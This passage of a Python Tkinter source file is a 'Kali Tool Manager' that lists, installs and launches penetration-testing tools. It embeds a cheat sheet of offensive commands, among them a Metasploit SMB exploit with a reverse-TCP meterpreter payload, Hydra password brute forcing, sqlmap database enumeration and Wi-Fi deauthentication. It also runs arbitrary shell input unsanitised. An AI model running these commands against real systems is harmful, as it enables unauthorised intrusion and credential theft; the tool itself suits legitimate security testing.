                writer = csv.DictWriter(csvfile, fieldnames=fieldnames, delimiter=delimiter)
                writer.writeheader()

                # Add sample rows with comprehensive examples
                sample_tools = [
                    {
                        'name': 'Nmap Network Scanner',
                        'package_name': 'nmap',
                        'category': 'Information Gathering',
                        'status': 'Installed',
                        'version': '7.94',
                        'latest_version': '7.94',
                        'description': 'Network discovery and security auditing tool',
                        'command': 'nmap',
                        'risk_level': 'Low',
                        'dependencies': 'python3'
                    },
                    {
                        'name': 'Metasploit Framework',
                        'package_name': 'metasploit-framework',
                        'category': 'Exploitation Tools',
                        'status': 'Installed',
                        'version': '6.3.0',
                        'latest_version': '6.3.0',
                        'description': 'Penetration testing framework with exploit development',
                        'command': 'msfconsole',
                        'risk_level': 'High',
                        'dependencies': 'ruby, postgresql'
                    },
                    {
                        'name': 'Wireshark',
                        'package_name': 'wireshark',
                        'category': 'Sniffing & Spoofing',
                        'status': 'Installed',
                        'version': '4.0.0',
                        'latest_version': '4.0.0',
                        'description': 'Network protocol analyzer for troubleshooting and analysis',
                        'command': 'wireshark',
                        'risk_level': 'Medium',
                        'dependencies': 'qt5'
                    }
                ]

                for tool in sample_tools:
                    writer.writerow(tool)

                # Add helpful comments at the end
                csvfile.write(f"\n# CSV Template for Kali Tool Manager\n")
                csvfile.write(f"# Delimiter used: '{delimiter}'\n")
                csvfile.write(f"# Required fields: name\n")
                csvfile.write(f"# Optional fields: all others\n")
                csvfile.write(f"# Available categories: {', '.join(self.kali_categories)}\n")
                csvfile.write(f"# Available statuses: {', '.join(self.tool_statuses)}\n")
                csvfile.write(f"# Risk levels: Low, Medium, High, Critical\n")

            messagebox.showinfo("Success", f"CSV template saved to {filename}\nDelimiter: '{delimiter}'")

        except Exception as e:
            messagebox.showerror("Error", f"Failed to generate template: {str(e)}")

    def ask_for_delimiter(self):
        """Ask user for preferred CSV delimiter"""
        import tkinter.simpledialog as simpledialog

        delimiter = simpledialog.askstring(
            "CSV Delimiter",
            "Choose CSV delimiter:\n\n, (comma) - Standard CSV\n; (semicolon) - European CSV\n\\t (tab) - TSV\n| (pipe) - Pipe separated\n\nEnter delimiter character:",
            initialvalue=','
        )

        if delimiter == '\\t':
            return '\t'
        elif delimiter and len(delimiter) == 1:
            return delimiter
        elif not delimiter:
            return None
        else:
            messagebox.showwarning("Invalid Delimiter",
                                   "Please enter a single character delimiter. Using comma as default.")
            return ','
    def generate_kali_tools_csv(self):
        """Generate a comprehensive CSV of Kali Linux tools"""
        try:
            # Get all installed packages from system
            result = subprocess.run(['dpkg', '-l'], capture_output=True, text=True, check=True)
            packages = []
            
            for line in result.stdout.split('\n'):
                if line.startswith('ii'):
                    parts = line.split()
                    if len(parts) >= 3:
                        package_name = parts[1]
                        version = parts[2]
                        description = ' '.join(parts[3:]) if len(parts) > 3 else ''
                        packages.append((package_name, version, description))
            
            # Enhanced Kali tool categories mapping
            tool_categories = {
                # Information Gathering
                'nmap': 'Information Gathering', 'recon-ng': 'Information Gathering',
                'maltego': 'Information Gathering', 'theharvester': 'Information Gathering',
                'dnsrecon': 'Information Gathering', 'sublist3r': 'Information Gathering',
                'amass': 'Information Gathering', 'spiderfoot': 'Information Gathering',
                'dnsenum': 'Information Gathering', 'fierce': 'Information Gathering',
                
                # Vulnerability Analysis
                'nikto': 'Vulnerability Analysis', 'openvas': 'Vulnerability Analysis',
                'nessus': 'Vulnerability Analysis', 'nexpose': 'Vulnerability Analysis',
                'skipfish': 'Vulnerability Analysis', 'wpscan': 'Vulnerability Analysis',
                'joomscan': 'Vulnerability Analysis', 'drozer': 'Vulnerability Analysis',
                'lynis': 'Vulnerability Analysis', 'golismero': 'Vulnerability Analysis',
                
                # Wireless Attacks
                'aircrack-ng': 'Wireless Attacks', 'kismet': 'Wireless Attacks',
                'reaver': 'Wireless Attacks', 'wifite': 'Wireless Attacks',
                'bully': 'Wireless Attacks', 'mdk4': 'Wireless Attacks',
                'hostapd': 'Wireless Attacks', 'pixiewps': 'Wireless Attacks',
                
                # Web Application Analysis
                'burpsuite': 'Web Application Analysis', 'sqlmap': 'Web Application Analysis',
                'dirb': 'Web Application Analysis', 'gobuster': 'Web Application Analysis',
                'whatweb': 'Web Application Analysis', 'wapiti': 'Web Application Analysis',
                'websploit': 'Web Application Analysis', 'commix': 'Web Application Analysis',
                'xsstrike': 'Web Application Analysis', 'xsser': 'Web Application Analysis',
                
                # Exploitation Tools
                'metasploit-framework': 'Exploitation Tools', 'armitage': 'Exploitation Tools',
                'beef-xss': 'Exploitation Tools', 'sqlmate': 'Exploitation Tools',
                'websploit': 'Exploitation Tools', 'exploitdb': 'Exploitation Tools',
                'searchsploit': 'Exploitation Tools', 'routersploit': 'Exploitation Tools',
                
                # Forensics Tools
                'autopsy': 'Forensics Tools', 'sleuthkit': 'Forensics Tools',
                'foremost': 'Forensics Tools', 'scalpel': 'Forensics Tools',
                'volatility': 'Forensics Tools', 'binwalk': 'Forensics Tools',
                'guymager': 'Forensics Tools', 'dc3dd': 'Forensics Tools',
                
                # Sniffing & Spoofing
                'wireshark': 'Sniffing & Spoofing', 'ettercap': 'Sniffing & Spoofing',
                'tcpdump': 'Sniffing & Spoofing', 'dsniff': 'Sniffing & Spoofing',
                'driftnet': 'Sniffing & Spoofing', 'macchanger': 'Sniffing & Spoofing',
                'rebind': 'Sniffing & Spoofing', 'yersinia': 'Sniffing & Spoofing',
                
                # Password Attacks
                'john': 'Password Attacks', 'hashcat': 'Password Attacks',
                'hydra': 'Password Attacks', 'crunch': 'Password Attacks',
                'cewl': 'Password Attacks', 'patator': 'Password Attacks',
                'hashid': 'Password Attacks', 'rcracki': 'Password Attacks',
                
                # Reverse Engineering
                'radare2': 'Reverse Engineering', 'ghidra': 'Reverse Engineering',
                'ollydbg': 'Reverse Engineering', 'edb-debugger': 'Reverse Engineering',
                'jd-gui': 'Reverse Engineering', 'apktool': 'Reverse Engineering',
                'jadx': 'Reverse Engineering', 'bytecode-viewer': 'Reverse Engineering',
                
                # Hardware Hacking
                'arduino': 'Hardware Hacking', 'android-sdk': 'Hardware Hacking',
                'apktool': 'Hardware Hacking', 'smali': 'Hardware Hacking',
                'binwalk': 'Hardware Hacking', 'flashrom': 'Hardware Hacking',
                
                # Reporting Tools
                'dradis': 'Reporting Tools', 'magic-tree': 'Reporting Tools',
                'casefile': 'Reporting Tools', 'faraday': 'Reporting Tools',
                'serpico': 'Reporting Tools', 'pipal': 'Reporting Tools',
                
                # Social Engineering Tools
                'social-engineer-toolkit': 'Social Engineering Tools',
                'phishing-frenzy': 'Social Engineering Tools',
                'beef-xss': 'Social Engineering Tools', 'setoolkit': 'Social Engineering Tools',
            }
            
            # Write to CSV
            filename = filedialog.asksaveasfilename(
                title="Save Kali Tools CSV",
                defaultextension=".csv",
                filetypes=[("CSV files", "*.csv"), ("All files", "*.*")]
            )
            
            if filename:
                with open(filename, 'w', newline='', encoding='utf-8') as csvfile:
                    fieldnames = [
                        'name', 'package_name', 'category', 'status', 'version', 
                        'latest_version', 'description', 'command', 'risk_level', 'dependencies'
                    ]
                    writer = csv.DictWriter(csvfile, fieldnames=fieldnames)
                    writer.writeheader()
                    
                    for package_name, version, description in packages:
                        # Determine category
                        category = 'Other'
                        for key, cat in tool_categories.items():
                            if key in package_name.lower():
                                category = cat
                                break
                        
                        # Determine risk level based on category
                        risk_mapping = {
                            'Information Gathering': 'Low',
                            'Reporting Tools': 'Low',
                            'Forensics Tools': 'Low',
                            'Hardware Hacking': 'Medium',
                            'Web Application Analysis': 'Medium',
                            'Vulnerability Analysis': 'Medium',
                            'Sniffing & Spoofing': 'Medium',
                            'Wireless Attacks': 'High',
                            'Password Attacks': 'High',
                            'Exploitation Tools': 'High',
                            'Social Engineering Tools': 'High',
                            'Reverse Engineering': 'Medium'
                        }
                        risk_level = risk_mapping.get(category, 'Medium')
                        
                        # Guess command (simplified)
                        command = package_name.split('-')[0] if '-' in package_name else package_name
                        
                        writer.writerow({
                            'name': package_name.replace('-', ' ').title(),
                            'package_name': package_name,
                            'category': category,
                            'status': 'Installed',
                            'version': version,
                            'latest_version': version,
                            'description': description,
                            'command': command,
                            'risk_level': risk_level,
                            'dependencies': ''
                        })
                
                messagebox.showinfo("Success", f"Generated CSV with {len(packages)} tools at {filename}")
                
        except subprocess.CalledProcessError as e:
            messagebox.showerror("Error", f"Failed to get package list: {e}")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to generate CSV: {e}")

    # Kali-specific functionality
    def scan_installed_tools(self):
        """Scan system for installed Kali tools"""
        try:
            # This is a simplified version - in reality, you'd want to check specific packages
            result = subprocess.run(['dpkg', '-l'], capture_output=True, text=True)
            
            if result.returncode == 0:
                packages = result.stdout.split('\n')
                installed_packages = []
                
                for pkg in packages:
                    if pkg.startswith('ii'):
                        parts = pkg.split()
                        if len(parts) >= 2:
                            installed_packages.append(parts[1])
                
                # Update database with installed status
                for package in installed_packages:
                    self.cursor.execute(
                        "UPDATE kali_tools SET status='Installed' WHERE package_name LIKE ?",
                        (f"%{package}%",)
                    )
                
                self.conn.commit()
                self.load_tools()
                self.update_stats()
                messagebox.showinfo("Success", f"Scanned {len(installed_packages)} installed packages")
            else:
                messagebox.showerror("Error", "Failed to scan installed packages")
                
        except Exception as e:
            messagebox.showerror("Error", f"Scan failed: {str(e)}")

    def install_tool(self):
        """Install selected tool using apt"""
        selection = self.tools_tree.selection()
        if not selection:
            messagebox.showerror("Error", "Please select a tool to install")
            return
        
        tool_id = self.tools_tree.item(selection[0])['values'][0]
        self.cursor.execute("SELECT package_name FROM kali_tools WHERE id=?", (tool_id,))
        result = self.cursor.fetchone()
        
        if not result or not result[0]:
            messagebox.showerror("Error", "No package name specified for this tool")
            return
        
        package_name = result[0]
        
        def install_thread():
            try:
                self.output_text.insert(tk.END, f"Installing {package_name}...\n")
                self.output_text.see(tk.END)
                
                result = subprocess.run(
                    ['sudo', 'apt', 'install', '-y', package_name],
                    capture_output=True, text=True
                )
                
                if result.returncode == 0:
                    self.output_text.insert(tk.END, f"Successfully installed {package_name}\n")
                    self.cursor.execute(
                        "UPDATE kali_tools SET status='Installed' WHERE id=?",
                        (tool_id,)
                    )
                    self.conn.commit()
                    self.load_tools()
                    self.update_stats()
                else:
                    self.output_text.insert(tk.END, f"Installation failed: {result.stderr}\n")
                
                self.output_text.see(tk.END)
                
            except Exception as e:
                self.output_text.insert(tk.END, f"Error: {str(e)}\n")
                self.output_text.see(tk.END)
        
        threading.Thread(target=install_thread, daemon=True).start()

    def launch_tool(self):
        """Launch selected tool"""
        selection = self.tools_tree.selection()
        if not selection:
            messagebox.showerror("Error", "Please select a tool to launch")
            return
        
        tool_id = self.tools_tree.item(selection[0])['values'][0]
        self.cursor.execute("SELECT command, name FROM kali_tools WHERE id=?", (tool_id,))
        result = self.cursor.fetchone()
        
        if not result or not result[0]:
            messagebox.showerror("Error", "No command specified for this tool")
            return
        
        command = result[0]
        tool_name = result[1]
        
        # Update usage count
        self.cursor.execute(
            "UPDATE kali_tools SET usage_count = usage_count + 1, last_used = ? WHERE id=?",
            (datetime.now(), tool_id)
        )
        self.conn.commit()
        
        # Record usage
        self.cursor.execute(
            "INSERT INTO tool_usage (tool_id, usage_time, command_used, success) VALUES (?, ?, ?, ?)",
            (tool_id, datetime.now(), command, True)
        )
        self.conn.commit()
        
        def launch_thread():
            try:
                self.output_text.insert(tk.END, f"Launching {tool_name}...\n")
                self.output_text.see(tk.END)
                
                # Open in new terminal
                subprocess.Popen(['x-terminal-emulator', '-e', command])
                
                self.output_text.insert(tk.END, f"Launched {tool_name} with command: {command}\n")
                self.output_text.see(tk.END)
                
            except Exception as e:
                self.output_text.insert(tk.END, f"Launch failed: {str(e)}\n")
                self.output_text.see(tk.END)
        
        threading.Thread(target=launch_thread, daemon=True).start()

    def execute_quick_command(self):
        """Execute quick command from entry"""
        command = self.quick_cmd_entry.get().strip()
        if not command:
            messagebox.showerror("Error", "Please enter a command")
            return
        
        def command_thread():
            try:
                self.output_text.insert(tk.END, f"Executing: {command}\n")
                self.output_text.see(tk.END)
                
                result = subprocess.run(command, shell=True, capture_output=True, text=True)
                
                self.output_text.insert(tk.END, f"Output:\n{result.stdout}\n")
                if result.stderr:
                    self.output_text.insert(tk.END, f"Errors:\n{result.stderr}\n")
                
                self.output_text.see(tk.END)
                
            except Exception as e:
                self.output_text.insert(tk.END, f"Command failed: {str(e)}\n")
                self.output_text.see(tk.END)
        
        threading.Thread(target=command_thread, daemon=True).start()

    def open_terminal(self):
        """Open a new terminal"""
        try:
            subprocess.Popen(['x-terminal-emulator'])
        except Exception as e:
            messagebox.showerror("Error", f"Failed to open terminal: {str(e)}")

    def check_updates(self):
        """Check for system updates"""
        def update_thread():
            try:
                self.output_text.insert(tk.END, "Checking for updates...\n")
                self.output_text.see(tk.END)
                
                result = subprocess.run(['sudo', 'apt', 'update'], capture_output=True, text=True)
                
                if result.returncode == 0:
                    self.output_text.insert(tk.END, "Update check completed\n")
                    
                    # Check upgradable packages
                    result = subprocess.run(['apt', 'list', '--upgradable'], capture_output=True, text=True)
                    self.output_text.insert(tk.END, f"Upgradable packages:\n{result.stdout}\n")
                else:
                    self.output_text.insert(tk.END, f"Update check failed: {result.stderr}\n")
                
                self.output_text.see(tk.END)
                
            except Exception as e:
                self.output_text.insert(tk.END, f"Update check failed: {str(e)}\n")
                self.output_text.see(tk.END)
        
        threading.Thread(target=update_thread, daemon=True).start()

    def get_common_cheat_sheets(self):
        """Return common Kali tool cheat sheets"""
        cheats = """
=== NMAP Cheat Sheet ===
nmap -sS -sV -O target.com          # Stealth scan + version + OS detection
nmap -p 1-1000 target.com           # Specific port range
nmap -A target.com                  # Aggressive scan
nmap --script vuln target.com       # Vulnerability scripts

=== Metasploit Cheat Sheet ===
msfconsole                          # Start Metasploit
use exploit/windows/smb/ms08_067_netapi
set RHOSTS target_ip
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST your_ip
exploit

=== John the Ripper ===
john --wordlist=wordlist.txt hashfile
john --format=nt hashfile
john --show hashfile

=== Hydra ===
hydra -l user -P passlist.txt ssh://target
hydra -L userlist.txt -p password ftp://target

=== SQLMap ===
sqlmap -u "http://site.com/page?id=1"
sqlmap -u "http://site.com/page?id=1" --dbs
sqlmap -u "http://site.com/page?id=1" -D database --tables

=== Aircrack-ng ===
airmon-ng start wlan0
airodump-ng wlan0mon
aireplay-ng --deauth 0 -a BSSID wlan0mon
aircrack-ng -b BSSID capture.cap -w wordlist.txt

=== Wireshark/Tshark ===
tshark -i eth0
tshark -r capture.pcap -Y "http.request"
tshark -r capture.pcap -T fields -e http.host

=== Burp Suite ===
# Set proxy: 127.0.0.1:8080
# Use intruder for brute force
# Use repeater for manual requests

=== Dirb/Dirbuster ===
dirb http://target.com
dirb http://target.com /usr/share/dirb/wordlists/common.txt
gobuster dir -u http://target.com -w wordlist.txt

=== Nikto ===
nikto -h http://target.com
nikto -h http://target.com -p 80,443

=== Masscan ===
masscan -p1-65535 192.168.1.0/24 --rate=1000
masscan -p80,443 192.168.1.0/24

=== Essential Commands ===
netdiscover -i eth0 -r 192.168.1.0/24
theharvester -d domain.com -l 500 -b google
maltego                                    # Start Maltego
armitage                                   # Start Armitage
wpscan --url http://target.com
        """
        return cheats

    # Additional methods for tool management
    def update_tool_database(self):
        """Update the tool database with common Kali tools"""
        common_tools = [
            ("nmap", "nmap", "Information Gathering", "nmap", "Installed", "Network mapper"),
            ("metasploit", "metasploit-framework", "Exploitation Tools", "msfconsole", "Installed", "Penetration testing framework"),
            ("wireshark", "wireshark", "Sniffing & Spoofing", "wireshark", "Installed", "Network protocol analyzer"),
            ("john", "john", "Password Attacks", "john", "Installed", "Password cracker"),
            ("hydra", "hydra", "Password Attacks", "hydra", "Installed", "Network logon cracker"),
            ("sqlmap", "sqlmap", "Web Application Analysis", "sqlmap", "Installed", "SQL injection tool"),
            ("aircrack-ng", "aircrack-ng", "Wireless Attacks", "aircrack-ng", "Installed", "Wireless security tools"),
            ("burpsuite", "burpsuite", "Web Application Analysis", "burpsuite", "Installed", "Web application security"),
            ("dirb", "dirb", "Web Application Analysis", "dirb", "Installed", "Web content scanner"),
            ("nikto", "nikto", "Web Application Analysis", "nikto", "Installed", "Web server scanner"),
        ]
        
        for tool in common_tools:
            try:
                self.cursor.execute('''
                    INSERT OR IGNORE INTO kali_tools 
                    (name, package_name, category, status, command, description)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', tool)
            except:
                pass
        
        self.conn.commit()
        self.load_tools()
        self.update_stats()
        messagebox.showinfo("Success", "Tool database updated with common Kali tools")

    def backup_database(self):
        """Backup database"""
        try:
            filename = filedialog.asksaveasfilename(
                defaultextension=".db",
                filetypes=[("Database files", "*.db"), ("All files", "*.*")]
            )
            
            if filename:
                import shutil
                shutil.copy2('kali_tool_manager.db', filename)
                messagebox.showinfo("Success", f"Database backed up to {filename}")
                
        except Exception as e:
            messagebox.showerror("Error", f"Backup failed: {str(e)}")

    def restore_database(self):
        """Restore database"""
        try:
            filename = filedialog.askopenfilename(
                filetypes=[("Database files", "*.db"), ("All files", "*.*")]
            )
            
            if filename:
                import shutil
                shutil.copy2(filename, 'kali_tool_manager.db')
                messagebox.showinfo("Success", "Database restored successfully")
                # Reload data
                self.load_tools()
                self.update_stats()
                
        except Exception as e:
            messagebox.showerror("Error", f"Restore failed: {str(e)}")

    def import_kali_tools(self):
        """Import standard Kali tool list"""
        # This would typically import from a file or online source
        messagebox.showinfo("Info", "This would import standard Kali tool metadata")

    def export_tool_list(self):
        """Export tool list to file"""
        try:
            filename = filedialog.asksaveasfilename(
                defaultextension=".csv",
                filetypes=[("CSV files", "*.csv"), ("JSON files", "*.json"), ("All files", "*.*")]
            )
            
            if filename:
                self.cursor.execute("SELECT * FROM kali_tools")
                tools = self.cursor.fetchall()
                
                if filename.endswith('.json'):
                    tools_list = []
                    for tool in tools:
                        tools_list.append({
                            'id': tool[0],
                            'name': tool[1],
                            'package_name': tool[2],
                            'category': tool[3],
                            'status': tool[4],
                            'version': tool[5],
                            'latest_version': tool[6],
                            'description': tool[7],
                            'command': tool[8]
                        })
                    
                    with open(filename, 'w', encoding='utf-8') as file:
                        json.dump(tools_list, file, indent=4)
                else:
                    with open(filename, 'w', newline='', encoding='utf-8') as file:
                        writer = csv.writer(file)
                        writer.writerow(['ID', 'Name', 'Package', 'Category', 'Status', 'Version', 'Latest Version', 'Description', 'Command'])
                        writer.writerows(tools)
                
                messagebox.showinfo("Success", f"Tool list exported to {filename}")
                
        except Exception as e:
            messagebox.showerror("Error", f"Export failed: {str(e)}")

    # Placeholder methods for additional functionality
    def check_tool_version(self):
        """Check version of selected tool"""
        messagebox.showinfo("Info", "Version check functionality")

    def view_man_page(self):
        """View man page for selected tool"""
        selection = self.tools_tree.selection()
        if selection:
            tool_name = self.tools_tree.item(selection[0])['values'][1]
            try:
                subprocess.Popen(['x-terminal-emulator', '-e', f'man {tool_name}'])
            except:
                messagebox.showerror("Error", f"Could not open man page for {tool_name}")

    def update_single_tool(self):
        """Update single tool"""
        self.install_tool()  # Similar to install for now

    def install_selected_tools(self):
        """Install multiple selected tools"""
        messagebox.showinfo("Info", "Bulk install functionality")

    def update_all_tools(self):
        """Update all installed tools"""
        def update_thread():
            try:
                self.output_text.insert(tk.END, "Updating all tools...\n")
                result = subprocess.run(['sudo', 'apt', 'upgrade', '-y'], capture_output=True, text=True)
                self.output_text.insert(tk.END, f"Update completed: {result.stdout}\n")
            except Exception as e:
                self.output_text.insert(tk.END, f"Update failed: {str(e)}\n")
        
        threading.Thread(target=update_thread, daemon=True).start()

    def load_installed_tools(self):
        """Load list of installed tools for installation tab"""
        # This would populate the installation tab with available tools
        pass

def main():
    # Check if running as root for some operations
    if os.geteuid() != 0:
        print("Note: Some features may require root privileges")
    
    root = tk.Tk()
    app = KaliToolManager(root)
    root.mainloop()

if __name__ == "__main__":
    main()
